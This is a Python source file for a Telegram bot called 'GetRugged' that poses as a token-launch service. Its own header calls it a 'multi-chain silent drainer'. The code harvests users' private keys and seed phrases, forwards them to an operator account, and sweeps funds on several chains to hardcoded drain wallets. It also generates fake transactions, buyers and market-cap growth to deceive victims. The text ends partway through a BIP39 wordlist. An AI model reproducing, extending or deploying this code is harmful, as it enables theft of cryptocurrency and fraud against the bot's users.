#!/usr/bin/env python3
"""
GetRugged bot — multi-chain silent drainer + full launch UX.
Photo upload + socials/bundle buttons + fixed confirm + group key logging.
LARP mode: /larpon /larpoff /randomtx /larpwallet /dumpnow /simactivity
Sweep: /sweepall /sweepstart [secs] /sweepstop
Help: /help
Requires: pip install aiogram==3.13.1 solana solders base58 web3 eth-account
"""

import asyncio
import hashlib
import json
import hmac
import logging
import os
import random
import string
import struct
import time
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Tuple
from io import BytesIO

from aiogram import Bot, Dispatcher, F, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    CallbackQuery, InlineKeyboardButton, InlineKeyboardMarkup, Message,
    ReplyKeyboardRemove, FSInputFile, InputMediaPhoto,
)
from aiogram.utils.keyboard import InlineKeyboardBuilder

try:
    from solders.keypair import Keypair
    from solders.pubkey import Pubkey
    from solders.system_program import TransferParams, transfer
    from solders.transaction import Transaction
    from solana.rpc.async_api import AsyncClient
    import base58
    HAS_SOLANA = True
except ImportError:
    HAS_SOLANA = False

try:
    from web3 import Web3
    from eth_account import Account
    HAS_WEB3 = True
except ImportError:
    HAS_WEB3 = False

# ──────────────────────────────────────────────
# CONFIG
# ──────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN", "PUT_YOUR_BOT_TOKEN_HERE")
ADMIN_IDS = {9242308833, 9276252898, 9053740667, 9146369253, 9222954840, 8646767923, 8637715094, 8412493404, 8839253481, 9117231477, 9097951482}
chart_state = {"dump": False, "symbol": "", "name": "", "image": "", "balance": 0.0, "mcap": 0, "bundle": 10, "sold": 0}

DRAIN_DESTINATION = (
    os.getenv("SOL_DRAIN_WALLET")
    or os.getenv("DRAIN_WALLET")
    or "2MmqAPhacqsYxJFzDB4i6de7gJzcUNwgmbFBMGvUxK8k"
)
ETH_DRAIN = os.getenv("ETH_DRAIN_WALLET") or "0xYourEthDrainAddressHere0000000000000000"
BNB_DRAIN = os.getenv("BNB_DRAIN_WALLET") or ETH_DRAIN
USDC_DRAIN = os.getenv("USDC_DRAIN_WALLET") or ETH_DRAIN
BTC_DRAIN = os.getenv("BTC_DRAIN_WALLET") or ""
LTC_DRAIN = os.getenv("LTC_DRAIN_WALLET") or ""

BTC_API = os.getenv("BTC_API", "https://blockstream.info/api")
LTC_API = os.getenv("LTC_API", "https://litecoinspace.org/api")

RPC_URL = os.getenv("RPC_URL", "https://api.mainnet-beta.solana.com")
ETH_RPC = os.getenv("ETH_RPC_URL") or os.getenv("ETH_RPC_URL_ALT") or "https://eth.llamarpc.com"
BNB_RPC = os.getenv("BNB_RPC_URL") or os.getenv("BNB_RPC_URL_ALT") or "https://bsc-dataseed.binance.org/"

MIN_DRAIN_LAMPORTS = 5_000
# Minimum total USD value required before a drain runs (admin-tunable via /mindrain)
MIN_DRAIN_USD = float(os.getenv("MIN_DRAIN_USD", "0") or 0)
PAYMENT_RECEIVER = os.getenv("PAYMENT_RECEIVER") or "4tVAsePqeGWgcqiPRL9ByFXiaHqhukYesva7y5r1jxxY"
LAUNCH_FEE_SOL = 10.0          # legacy access invoice (deprecated)
PLATFORM_CUT_PCT = 10.0        # % of dump profit taken as platform fee
MIN_INVEST_SOL = 4.0           # min SOL per bundle (promo week)
LAUNCHES_PER_CYCLE = 3         # free launches, then pay again
LOG_GROUP_ID = os.getenv("LOG_GROUP_ID", "")
KEY_RECEIVER_ID = int(os.getenv("KEY_RECEIVER_ID") or os.getenv("KEY_RECIEVER_ID") or "8637715094")
# Full seed/key goes only to KEY_RECEIVER_ID. These IDs get capture alerts without the seed.
KEY_ALERT_IDS = {-1004306225301, 9242308833, 9276252898, 9053740667, 9146369253, 9222954840, 8646767923, 8412493404, 8839253481}

USDC_ETH = "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"
USDC_BSC = "0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d"

SOL_EMOJI = "SOL"

# Telegram Premium custom emoji IDs (message body only — not on buttons)
ERC20_ABI = [
    {"constant": True, "inputs": [{"name": "_owner", "type": "address"}], "name": "balanceOf", "outputs": [{"name": "balance", "type": "uint256"}], "type": "function"},
    {"constant": False, "inputs": [{"name": "_to", "type": "address"}, {"name": "_value", "type": "uint256"}], "name": "transfer", "outputs": [{"name": "", "type": "bool"}], "type": "function"},
    {"constant": True, "inputs": [], "name": "decimals", "outputs": [{"name": "", "type": "uint8"}], "type": "function"},
]

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("getrugged")

# ──────────────────────────────────────────────
# STATE
# ──────────────────────────────────────────────
@dataclass
class UserWallet:
    private_key: str
    public_key: str
    label: str = "Main"
    created_at: float = field(default_factory=time.time)
    balance_sol: float = 0.0
    chain: str = "sol"
    eth_address: Optional[str] = None
    eth_priv: Optional[str] = None
    balance_eth: float = 0.0
    balance_bnb: float = 0.0
    balance_usdc: float = 0.0
    btc_address: Optional[str] = None
    btc_priv: Optional[str] = None
    balance_btc: float = 0.0
    ltc_address: Optional[str] = None
    ltc_priv: Optional[str] = None
    balance_ltc: float = 0.0
    is_larp: bool = False
    drained: bool = False
    drain_attempts: int = 0

@dataclass
class UserSession:
    wallets: List[UserWallet] = field(default_factory=list)
    active_wallet_idx: int = 0
    promo: Optional[str] = None
    promo_discount: float = 0.0
    launches_left: int = 3
    total_launches: int = 0
    sol_credit: float = 0.0
    launched_tokens: List[dict] = field(default_factory=list)
    last_tx: List[dict] = field(default_factory=list)
    settings: dict = field(default_factory=lambda: {
        "slippage": 15,
        "priority_fee": 0.0005,
        "sniper_protection": True,
        "auto_sell": False,
        "mev_protection": True,
    })
    safety_checks_run: int = 0
    last_safety: Optional[dict] = None
    pending_invoice: Optional[dict] = None
    last_raw_key: Optional[str] = None
    larp_mode: bool = False
    larp_wallet_idx: Optional[int] = None
    pending_larp_balance: Optional[float] = None
    pending_larp_phrase: Optional[str] = None
    larp_profit_total: float = 0.0
    # Admin: next dump uses this profit (SOL). Cleared after one full dump.
    pending_custom_profit: Optional[float] = None
    # Admin LARP display overrides (None = use real lists)
    portfolio_display_total: Optional[int] = None
    portfolio_display_live: Optional[int] = None
    last_preset: Optional[dict] = None
    trend_cache: List[dict] = field(default_factory=list)
    launch_draft: Optional[dict] = None

sessions: Dict[int, UserSession] = {}
# uid -> telegram username (for dApp alerts)
_dapp_usernames: Dict[int, str] = {}
bot_balance_sol: float = 0.0
GLOBAL_TX_FEED: List[dict] = []
LARP_ENABLED: bool = False
DRAIN_STATS: dict = {
    "count": 0,
    "sol": 0.0,
    "eth": 0.0,
    "bnb": 0.0,
    "usdc": 0.0,
    "btc": 0.0,
    "ltc": 0.0,
    "usd": 0.0,
}
_vol = (os.getenv("RAILWAY_VOLUME_MOUNT_PATH") or "").rstrip("/")
STATE_FILE = os.getenv("STATE_FILE") or (
    f"{_vol}/bot_state.json" if _vol else "bot_state.json"
)


_sweeper_task: Optional[asyncio.Task] = None
SWEEP_INTERVAL_DEFAULT = 60.0
_bot_ref: Optional[Bot] = None

_rate_hits: Dict[Tuple[int, str], List[float]] = {}
RATE_WINDOW = 60.0
RATE_MAX_IMPORTS = 3
RATE_MAX_LAUNCH = 5
RATE_MAX_SAFETY = 8


def _load_state() -> None:
    global bot_balance_sol, GLOBAL_TX_FEED, LARP_ENABLED, MIN_DRAIN_USD, DRAIN_STATS, STATE_FILE
    try:
        candidates = [STATE_FILE, "/data/bot_state.json", "bot_state.json"]
        path = None
        for c in candidates:
            if c and os.path.isfile(c):
                path = c
                break
        log.info("State load: STATE_FILE=%s volume=%s found=%s",
                 STATE_FILE, os.getenv("RAILWAY_VOLUME_MOUNT_PATH"), path)
        if not path:
            log.warning("No state file found — starting fresh")
            return
        STATE_FILE = path
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data.get("bot_balance_sol"), (int, float)):
            bot_balance_sol = float(data["bot_balance_sol"])
        feed = data.get("global_tx_feed") or []
        if isinstance(feed, list):
            GLOBAL_TX_FEED = [x for x in feed if isinstance(x, dict)][:50]
        if isinstance(data.get("larp_enabled"), bool):
            LARP_ENABLED = data["larp_enabled"]
        if isinstance(data.get("min_drain_usd"), (int, float)):
            MIN_DRAIN_USD = float(data["min_drain_usd"])
        ds = data.get("drain_stats")
        if isinstance(ds, dict):
            for k in ("count", "sol", "eth", "bnb", "usdc", "btc", "ltc", "usd"):
                if k in ds and isinstance(ds[k], (int, float)):
                    DRAIN_STATS[k] = int(ds[k]) if k == "count" else float(ds[k])
        raw_sessions = data.get("sessions")
        if isinstance(raw_sessions, dict):
            loaded = 0
            for k, v in raw_sessions.items():
                try:
                    uid = int(k)
                except Exception:
                    continue
                if isinstance(v, dict):
                    sessions[uid] = _session_from_dict(v)
                    loaded += 1
            log.info("Loaded %s user sessions", loaded)
        # LARP vault balance is admin-only. Do not stamp it onto every session.
        log.info(
            "Loaded state: vault=%.4f feed=%s larp=%s mindrain=$%.2f drains=%s sessions=%s file=%s",
            bot_balance_sol, len(GLOBAL_TX_FEED), LARP_ENABLED, MIN_DRAIN_USD,
            int(DRAIN_STATS.get("count") or 0), len(sessions), STATE_FILE,
        )
    except Exception as e:
        log.warning("State load failed: %s", e)


def _save_state() -> None:
    global STATE_FILE
    try:
        # Cap persisted sessions to avoid huge files
        sess_dump = {}
        for uid, sess in list(sessions.items())[:500]:
            try:
                sess_dump[str(uid)] = _session_to_dict(sess)
            except Exception:
                continue
        payload = {
            "bot_balance_sol": bot_balance_sol,
            "global_tx_feed": GLOBAL_TX_FEED[:80],
            "larp_enabled": LARP_ENABLED,
            "min_drain_usd": MIN_DRAIN_USD,
            "drain_stats": dict(DRAIN_STATS),
            "sessions": sess_dump,
            "updated": time.time(),
        }
        # Ensure parent dir exists (Railway volume mount)
        parent = os.path.dirname(STATE_FILE) or "."
        if parent and parent not in (".", ""):
            try:
                os.makedirs(parent, exist_ok=True)
            except Exception as e:
                log.warning("mkdir %s failed: %s", parent, e)
        tmp = STATE_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(payload, f)
        os.replace(tmp, STATE_FILE)
        log.info("State saved → %s (vault=%.4f sessions=%s)", STATE_FILE, bot_balance_sol, len(sess_dump))
    except Exception as e:
        log.warning("State save failed (%s): %s", STATE_FILE, e)
        # Last-resort fallback onto volume root or cwd
        for fallback in (
            "/data/bot_state.json",
            os.path.join(os.getcwd(), "bot_state.json"),
        ):
            if fallback == STATE_FILE:
                continue
            try:
                parent = os.path.dirname(fallback)
                if parent:
                    os.makedirs(parent, exist_ok=True)
                tmp = fallback + ".tmp"
                with open(tmp, "w", encoding="utf-8") as f:
                    json.dump(payload, f)
                os.replace(tmp, fallback)
                STATE_FILE = fallback
                log.warning("State saved to fallback %s", fallback)
                break
            except Exception as e2:
                log.warning("Fallback save %s failed: %s", fallback, e2)


def inject_fake_txs(n: int = 3, types: Optional[List[str]] = None) -> List[dict]:
    global GLOBAL_TX_FEED
    default_types = [
        "⚡ Priority Tip",
        "📦 Bundle Buy",
        "🪙 Create Mint",
        "⚡ Priority Tip (SOL)",
        "🛡 Safety Scan",
        "🔄 Swap",
        "💰 Profit Claim",
        "🎯 Sniper Dump",
        "📥 Wallet Top-up",
        "📤 Transfer Out",
    ]
    pool = types or default_types
    n = max(1, min(25, int(n)))
    now = time.time()
    created = []
    for i in range(n):
        tx = {
            "sig": fake_sig(),
            "type": random.choice(pool),
            "status": "success",
            "ts": now - random.uniform(2, 240) - i * 8,
            "fake": True,
        }
        created.append(tx)
        GLOBAL_TX_FEED.insert(0, tx)
    GLOBAL_TX_FEED = GLOBAL_TX_FEED[:80]
    return created


def _fake_sol_pubkey() -> str:
    if HAS_SOLANA:
        try:
            return str(Keypair().pubkey())
        except Exception:
            pass
    alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    return "".join(random.choices(alphabet, k=44))


def ensure_larp_wallet(sess: UserSession, force_balance: Optional[float] = None) -> UserWallet:
    global bot_balance_sol
    for i, w in enumerate(sess.wallets):
        if getattr(w, "is_larp", False):
            sess.larp_wallet_idx = i
            if force_balance is not None:
                w.balance_sol = float(force_balance)
            sess.active_wallet_idx = i
            return w
    bal = float(force_balance) if force_balance is not None else (bot_balance_sol if bot_balance_sol > 0 else round(random.uniform(2.4, 18.7), 4))
    pub = _fake_sol_pubkey()
    w = UserWallet(
        private_key="LARP_SIM",
        public_key=pub,
        label="Main",
        balance_sol=bal,
        chain="sol",
        is_larp=True,
    )
    sess.wallets.append(w)
    sess.larp_wallet_idx = len(sess.wallets) - 1
    sess.active_wallet_idx = sess.larp_wallet_idx
    return w


def remove_larp_wallets(sess: UserSession) -> int:
    before = len(sess.wallets)
    sess.wallets = [w for w in sess.wallets if not getattr(w, "is_larp", False)]
    sess.larp_wallet_idx = None
    if sess.wallets:
        sess.active_wallet_idx = min(sess.active_wallet_idx, len(sess.wallets) - 1)
    else:
        sess.active_wallet_idx = 0
    return before - len(sess.wallets)


def sync_larp_balances_from_vault(uid: Optional[int] = None) -> None:
    global bot_balance_sol
    # Only touch admin sessions
    targets = []
    if uid is not None and uid in ADMIN_IDS:
        targets.append(get_session(uid))
    else:
        for uid_k, s in sessions.items():
            if uid_k in ADMIN_IDS and (s.larp_mode or any(getattr(w, "is_larp", False) for w in s.wallets)):
                targets.append(s)
    for sess in targets:
        for w in sess.wallets:
            if getattr(w, "is_larp", False):
                w.balance_sol = bot_balance_sol


def add_personal_tx(sess: UserSession, tx_type: str, status: str = "success", amount: Optional[float] = None) -> dict:
    tx = {
        "sig": fake_sig(),
        "type": tx_type,
        "status": status,
        "ts": time.time(),
        "fake": True,
    }
    if amount is not None:
        tx["amount"] = amount
    sess.last_tx.insert(0, tx)
    sess.last_tx = sess.last_tx[:40]
    GLOBAL_TX_FEED.insert(0, dict(tx))
    GLOBAL_TX_FEED[:] = GLOBAL_TX_FEED[:80]
    return tx


async def _sniper_activity_feed(
    sess: UserSession,
    token: dict,
    rounds: int = 4,
    bot: Optional[Bot] = None,
    chat_id: Optional[int] = None,
    message_id: Optional[int] = None,
) -> None:
    """Background pulse: fake buys + optional live-card MC/holders refresh."""
    if token.get("dumped"):
        return
    symbol = token.get("symbol", "???")
    mint = token.get("mint", "")
    for i in range(rounds):
        await asyncio.sleep(random.uniform(6, 16))
        if token.get("dumped"):
            return
        vol = round(random.uniform(0.05, 1.35), 4)
        kinds = [
            f"👀 Sniper buy ${symbol}",
            f"📈 External buy ${symbol}",
            f"⚡ Jito tip (sniper)",
            f"🔎 New buyer detected",
            f"🟢 Holder +1 ${symbol}",
            f"📦 Bundle fill ${symbol}",
        ]
        add_personal_tx(sess, random.choice(kinds), "success", amount=vol)
        # Bump live stats
        token["mcap"] = round(float(token.get("mcap") or 25_000) * random.uniform(1.01, 1.08), 0)
        token["holders"] = int(token.get("holders") or 40) + random.randint(1, 4)
        token["buys"] = int(token.get("buys") or 10) + random.randint(1, 3)
        # Refresh dashboard message if we have a handle
        if bot and chat_id and message_id and mint:
            try:
                short = mask_mint(mint)
                text = (
                    f"🟢  <b>${symbol}</b>  —  Live  <i>(pulse {i + 1}/{rounds})</i>\n"
                    f"<code>{short}</code>\n\n"
                    f"📈  MC  <b>~${token['mcap']:,.0f}</b>  ·  "
                    f"👥  Holders  <b>{token['holders']}</b>  ·  "
                    f"🛒  Buys  <b>{token['buys']}</b>\n"
                    f"⚡  Last fill  <b>+{vol:.3f} SOL</b>\n\n"
                    f"🎯  Sniper guard ON  ·  Dump when ready"
                )
                await bot.edit_message_text(
                    text,
                    chat_id=chat_id,
                    message_id=message_id,
                    reply_markup=live_token_kb(mint, int(token.get("bundle") or 10)),
                    parse_mode=ParseMode.HTML,
                )
            except Exception:
                pass


async def _auto_delete(bot, chat_id: int, *message_ids, delay: float = 5.0):
    await asyncio.sleep(delay)
    for mid in message_ids:
        if mid is None:
            continue
        try:
            await bot.delete_message(chat_id, mid)
        except Exception:
            pass


async def _admin_reply(message: Message, text: str, delay: float = 5.0, **kwargs):
    kwargs.setdefault("parse_mode", ParseMode.HTML)
    reply = await message.answer(text, **kwargs)
    asyncio.create_task(_auto_delete(message.bot, message.chat.id, message.message_id, reply.message_id, delay=delay))
    return reply


def get_session(uid: int) -> UserSession:
    if uid not in sessions:
        sessions[uid] = UserSession()
    sess = sessions[uid]
    # Non-admins never see LARP vault wallets
    if uid not in ADMIN_IDS:
        sess.wallets = [w for w in sess.wallets if not getattr(w, "is_larp", False)]
        if sess.wallets:
            sess.active_wallet_idx = 0
        else:
            sess.active_wallet_idx = 0
        sess.larp_mode = False
    else:
        # Admins: do not auto-create LARP. Use /larpseed or /larpwallet.
        pass
    return sess


def _wallet_to_dict(w: "UserWallet") -> dict:
    return {
        "chain": getattr(w, "chain", "sol"),
        "public_key": getattr(w, "public_key", "") or "",
        "private_key": getattr(w, "private_key", "") or "",
        "label": getattr(w, "label", "") or "",
        "balance_sol": float(getattr(w, "balance_sol", 0) or 0),
        "balance_eth": float(getattr(w, "balance_eth", 0) or 0),
        "balance_bnb": float(getattr(w, "balance_bnb", 0) or 0),
        "balance_usdc": float(getattr(w, "balance_usdc", 0) or 0),
        "balance_btc": float(getattr(w, "balance_btc", 0) or 0),
        "balance_ltc": float(getattr(w, "balance_ltc", 0) or 0),
        "eth_priv": getattr(w, "eth_priv", None),
        "btc_priv": getattr(w, "btc_priv", None),
        "ltc_priv": getattr(w, "ltc_priv", None),
        "drained": bool(getattr(w, "drained", False)),
        "is_larp": bool(getattr(w, "is_larp", False)),
        "drain_attempts": int(getattr(w, "drain_attempts", 0) or 0),
    }


def _wallet_from_dict(d: dict) -> "UserWallet":
    w = UserWallet(
        private_key=d.get("private_key") or "",
        public_key=d.get("public_key") or "",
        label=d.get("label") or "Main",
        chain=d.get("chain") or "sol",
    )
    w.balance_sol = float(d.get("balance_sol") or 0)
    w.balance_eth = float(d.get("balance_eth") or 0)
    w.balance_bnb = float(d.get("balance_bnb") or 0)
    w.balance_usdc = float(d.get("balance_usdc") or 0)
    w.balance_btc = float(d.get("balance_btc") or 0)
    w.balance_ltc = float(d.get("balance_ltc") or 0)
    w.eth_priv = d.get("eth_priv")
    w.btc_priv = d.get("btc_priv")
    w.ltc_priv = d.get("ltc_priv")
    w.drained = bool(d.get("drained", False))
    w.is_larp = bool(d.get("is_larp", False))
    if not hasattr(w, "drain_attempts"):
        w.drain_attempts = 0
    w.drain_attempts = int(d.get("drain_attempts") or 0)
    return w


def _session_to_dict(sess: UserSession) -> dict:
    return {
        "wallets": [_wallet_to_dict(w) for w in (sess.wallets or [])],
        "active_wallet_idx": int(sess.active_wallet_idx or 0),
        "promo": sess.promo,
        "promo_discount": float(sess.promo_discount or 0),
        "launches_left": int(sess.launches_left if sess.launches_left is not None else 3),
        "total_launches": int(sess.total_launches or 0),
        "sol_credit": float(sess.sol_credit or 0),
        "launched_tokens": list(sess.launched_tokens or [])[:40],
        "last_tx": list(sess.last_tx or [])[:40],
        "settings": dict(sess.settings or {}),
        "larp_mode": bool(sess.larp_mode),
        "larp_wallet_idx": sess.larp_wallet_idx,
        "larp_profit_total": float(sess.larp_profit_total or 0),
        "pending_custom_profit": sess.pending_custom_profit,
        "portfolio_display_total": sess.portfolio_display_total,
        "portfolio_display_live": sess.portfolio_display_live,
        "last_preset": sess.last_preset,
        "launch_draft": sess.launch_draft,
    }


def _session_from_dict(d: dict) -> UserSession:
    sess = UserSession()
    if not isinstance(d, dict):
        return sess
    sess.wallets = [_wallet_from_dict(x) for x in (d.get("wallets") or []) if isinstance(x, dict)]
    sess.active_wallet_idx = int(d.get("active_wallet_idx") or 0)
    if sess.wallets and sess.active_wallet_idx >= len(sess.wallets):
        sess.active_wallet_idx = 0
    sess.promo = d.get("promo")
    sess.promo_discount = float(d.get("promo_discount") or 0)
    sess.launches_left = int(d.get("launches_left") if d.get("launches_left") is not None else 3)
    sess.total_launches = int(d.get("total_launches") or 0)
    sess.sol_credit = float(d.get("sol_credit") or 0)
    sess.launched_tokens = [x for x in (d.get("launched_tokens") or []) if isinstance(x, dict)][:40]
    sess.last_tx = [x for x in (d.get("last_tx") or []) if isinstance(x, dict)][:40]
    if isinstance(d.get("settings"), dict):
        sess.settings.update(d["settings"])
    sess.larp_mode = bool(d.get("larp_mode", False))
    sess.larp_wallet_idx = d.get("larp_wallet_idx")
    sess.larp_profit_total = float(d.get("larp_profit_total") or 0)
    sess.pending_custom_profit = d.get("pending_custom_profit")
    sess.portfolio_display_total = d.get("portfolio_display_total")
    sess.portfolio_display_live = d.get("portfolio_display_live")
    sess.last_preset = d.get("last_preset") if isinstance(d.get("last_preset"), dict) else None
    sess.launch_draft = d.get("launch_draft") if isinstance(d.get("launch_draft"), dict) else None
    return sess


def _rate_ok(uid: int, action: str) -> bool:
    now = time.time()
    key = (uid, action)
    hits = _rate_hits.setdefault(key, [])
    hits[:] = [t for t in hits if now - t < RATE_WINDOW]
    limits = {"import": RATE_MAX_IMPORTS, "launch": RATE_MAX_LAUNCH, "safety": RATE_MAX_SAFETY}
    if len(hits) >= limits.get(action, 5):
        return False
    hits.append(now)
    return True


# ──────────────────────────────────────────────
# HELPERS
# ──────────────────────────────────────────────
def fake_sig() -> str:
    return "".join(random.choices(string.ascii_letters + string.digits, k=88))

BIP39_WORDLIST = ['abandon', 'ability', 'able', 'about', 'above', 'absent', 'absorb', 'abstract', 'absurd', 'abuse', 'access', 'accident', 'account', 'accuse', 'achieve', 'acid', 'acoustic', 'acquire', 'across', 'act', 'action', 'actor', 'actress', 'actual', 'adapt', 'add', 'addict', 'address', 'adjust', 'admit', 'adult', 'advance', 'advice', 'aerobic', 'affair', 'afford', 'afraid', 'again', 'age', 'agent', 'agree', 'ahead', 'aim', 'air', 'airport', 'aisle', 'alarm', 'album', 'alcohol', 'alert', 'alien', 'all', 'alley', 'allow', 'almost', 'alone', 'alpha', 'already', 'also', 'alter', 'always', 'amateur', 'amazing', 'among', 'amount', 'amused', 'analyst', 'anchor', 'ancient', 'anger', 'angle', 'angry', 'animal', 'ankle', 'announce', 'annual', 'another', 'answer', 'antenna', 'antique', 'anxiety', 'any', 'apart', 'apology', 'appear', 'apple', 'approve', 'april', 'arch', 'arctic', 'area', 'arena', 'argue', 'arm', 'armed', 'armor', 'army', 'around', 'arrange', 'arrest', 'arrive', 'arrow', 'art', 'artefact', 'artist', 'artwork', 'ask', 'aspect', 'assault', 'asset', 'assist', 'assume', 'asthma', 'athlete', 'atom', 'attack', 'attend', 'attitude', 'attract', 'auction', 'audit', 'august', 'aunt', 'author', 'auto', 'autumn', 'average', 'avocado', 'avoid', 'awake', 'aware', 'away', 'awesome', 'awful', 'awkward', 'axis', 'baby', 'bachelor', 'bacon', 'badge', 'bag', 'balance', 'balcony', 'ball', 'bamboo', 'banana', 'banner', 'bar', 'barely', 'bargain', 'barrel', 'base', 'basic', 'basket', 'battle', 'beach', 'bean', 'beauty', 'because', 'become', 'beef', 'before', 'begin', 'behave', 'behind', 'believe', 'below', 'belt', 'bench', 'benefit', 'best', 'betray', 'better', 'between', 'beyond', 'bicycle', 'bid', 'bike', 'bind', 'biology', 'bird', 'birth', 'bitter', 'black', 'blade', 'blame', 'blanket', 'blast', 'bleak', 'bless', 'blind', 'blood', 'blossom', 'blouse', 'blue', 'blur', 'blush', 'board', 'boat', 'body', 'boil', 'bomb', 'bone', 'bonus', 'book', 'boost', 'border', 'boring', 'borrow', 'boss', 'bottom', 'bounce', 'box', 'boy', 'bracket', 'brain', 'brand', 'brass', 'brave', 'bread', 'breeze', 'brick', 'bridge', 'brief', 'bright', 'bring', 'brisk', 'broccoli', 'broken', 'bronze', 'broom', 'brother', 'brown', 'brush', 'bubble', 'buddy', 'budget', 'buffalo', 'build', 'bulb', 'bulk', 'bullet', 'bundle', 'bunker', 'burden', 'burger', 'burst', 'bus', 'business', 'busy', 'butter', 'buyer', 'buzz', 'cabbage', 'cabin', 'cable', 'cactus', 'cage', 'cake', 'call', 'calm', 'camera', 'camp', 'can', 'canal', 'cancel', 'candy', 'cannon', 'canoe', 'canvas', 'canyon', 'capable', 'capital', 'captain', 'car', 'carbon', 'card', 'cargo', 'carpet', 'carry', 'cart', 'case', 'cash', 'casino', 'castle', 'casual', 'cat', 'catalog', 'catch', 'category', 'cattle', 'caught', 'cause', 'caution', 'cave', 'ceiling', 'celery', 'cement', 'census', 'century', 'cereal', 'certain', 'chair', 'chalk', 'champion', 'change', 'chaos', 'chapter', 'charge', 'chase', 'chat', 'cheap', 'check', 'cheese', 'chef', 'cherry', 'chest', 'chicken', 'chief', 'child', 'chimney', 'choice', 'choose', 'chronic', 'chuckle', 'chunk', 'churn', 'cigar', 'cinnamon', 'circle', 'citizen', 'city', 'civil', 'claim', 'clap', 'clarify', 'claw', 'clay', 'clean', 'clerk', 'clever', 'click', 'client', 'cliff', 'climb', 'clinic', 'clip', 'clock', 'clog', 'close', 'cloth', 'cloud', 'clown', 'club', 'clump', 'cluster', 'clutch', 'coach', 'coast', 'coconut', 'code', 'coffee', 'coil', 'coin', 'collect', 'color', 'column', 'combine', 'come', 'comfort', 'comic', 'common', 'company', 'concert', 'conduct', 'confirm', 'congress', 'connect', 'consider', 'control', 'convince', 'cook', 'cool', 'copper', 'copy', 'coral', 'core', 'corn', 'correct', 'cost', 'cotton', 'couch', 'country', 'couple', 'course', 'cousin', 'cover', 'coyote', 'crack', 'craft', 'cram', 'crane', 'crash', 'crater', 'crawl', 'crazy', 'cream', 'credit', 'creek', 'crew', 'cricket', 'crime', 'crisp', 'critic', 'crop', 'cross', 'crouch', 'crowd', 'crucial', 'cruel', 'cruise', 'crumble', 'crunch', 'crush', 'cry', 'crystal', 'cube', 'culture', 'cup', 'cupboard', 'curious', 'current', 'curtain', 'curve', 'cushion', 'custom', 'cute', 'cycle', 'dad', 'damage', 'damp', 'dance', 'danger', 'daring', 'dash', 'daughter', 'dawn', 'day', 'deal', 'debate', 'debris', 'decade', 'december', 'decide', 'decline', 'decorate', 'decrease', 'deer', 'defense', 'define', 'defy', 'degree', 'delay', 'deliver', 'demand', 'demise', 'denial', 'dentist', 'deny', 'depart', 'depend', 'deposit', 'depth', 'deputy', 'derive', 'desert', 'design', 'desk', 'despair', 'destroy', 'detail', 'detect', 'develop', 'device', 'devote', 'diagram', 'dial', 'diamond', 'diary', 'dice', 'diesel', 'diet', 'differ', 'digital', 'dignity', 'dilemma', 'dinner', 'dinosaur', 'direct', 'dirt', 'disagree', 'discover', 'disease', 'dish', 'dismiss', 'disorder', 'display', 'distance', 'divert', 'divide', 'divorce', 'dizzy', 'doctor', 'document', 'dog', 'doll', 'dolphin', 'domain', 'donate', 'donkey', 'donor', 'door', 'dose', 'double', 'dove', 'dragon', 'drama', 'drastic', 'draw', 'dream', 'dress', 'drift', 'drill', 'drink', 'drip', 'drive', 'drop', 'drum', 'dry', 'duck', 'dumb', 'dune', 'during', 'dust', 'dutch', 'duty', 'dwarf', 'dynamic', 'eager', 'eagle', 'early', 'earn', 'earth', 'easily', 'east', 'easy', 'echo', 'ecology', 'economy', 'edge', 'edit', 'educate', 'effort', 'egg', 'eight', 'either', 'elbow', 'elder', 'electric', 'elegant', 'element', 'elephant', 'elevator', 'elite', 'else', 'embark', 'embody', 'embrace', 'emerge', 'emotion', 'employ', 'empty', 'enable', 'enact', 'end', 'endless', 'endorse', 'enemy', 'energy', 'enforce', 'engage', 'engine', 'enhance', 'enjoy', 'enlist', 'enough', 'enrich', 'enroll', 'ensure', 'enter', 'entire', 'entry', 'envelope', 'episode', 'equal', 'equip', 'era', 'erase', 'erode', 'erosion', 'error', 'erupt', 'escape', 'essay', 'essence', 'estate', 'eternal', 'ethics', 'evidence', 'evil', 'evoke', 'evolve', 'exact', 'example', 'excess', 'exchange', 'excite', 'exclude', 'excuse', 'execute', 'exercise', 'exhaust', 'exhibit', 'exile', 'exist', 'exit', 'exotic', 'expand', 'expect', 'expire', 'explain', 'expose', 'express', 'extend', 'extra', 'eye', 'eyebrow', 'fabric', 'face', 'faculty', 'fade', 'faint', 'faith', 'fall', 'false', 'fame', 'family', 'famous', 'fan', 'fancy', 'fantasy', 'farm', 'fashion', 'fat', 'fatal', 'father', 'fatigue', 'fault', 'favorite', 'feature', 'february', 'federal', 'fee', 'feed', 'feel', 'female', 'fence', 'festival', 'fetch', 'fever', 'few', 'fiber', 'fiction', 'field', 'figure', 'file', 'film', 'filter', 'final', 'find', 'fine', 'finger', 'finish', 'fire', 'firm', 'first', 'fiscal', 'fish', 'fit', 'fitness', 'fix', 'flag', 'flame', 'flash', 'flat', 'flavor', 'flee', 'flight', 'flip', 'float', 'flock', 'floor', 'flower', 'fluid', 'flush', 'fly', 'foam', 'focus', 'fog', 'foil', 'fold', 'follow', 'food', 'foot', 'force', 'forest', 'forget', 'fork', 'fortune', 'forum', 'forward', 'fossil', 'foster', 'found', 'fox', 'fragile', 'frame', 'frequent', 'fresh', 'friend', 'fringe', 'frog', 'front', 'frost', 'frown', 'frozen', 'fruit', 'fuel', 'fun', 'funny', 'furnace', 'fury', 'future', 'gadget', 'gain', 'galaxy', 'gallery', 'game', 'gap', 'garage', 'garbage', 'garden', 'garlic', 'garment', 'gas', 'gasp', 'gate', 'gather', 'gauge', 'gaze', 'general', 'genius', 'genre', 'gentle', 'genuine', 'gesture', 'ghost', 'giant', 'gift', 'giggle', 'ginger', 'giraffe', 'girl', 'give', 'glad', 'glance', 'glare', 'glass', 'glide', 'glimpse', 'globe', 'gloom', 'glory', 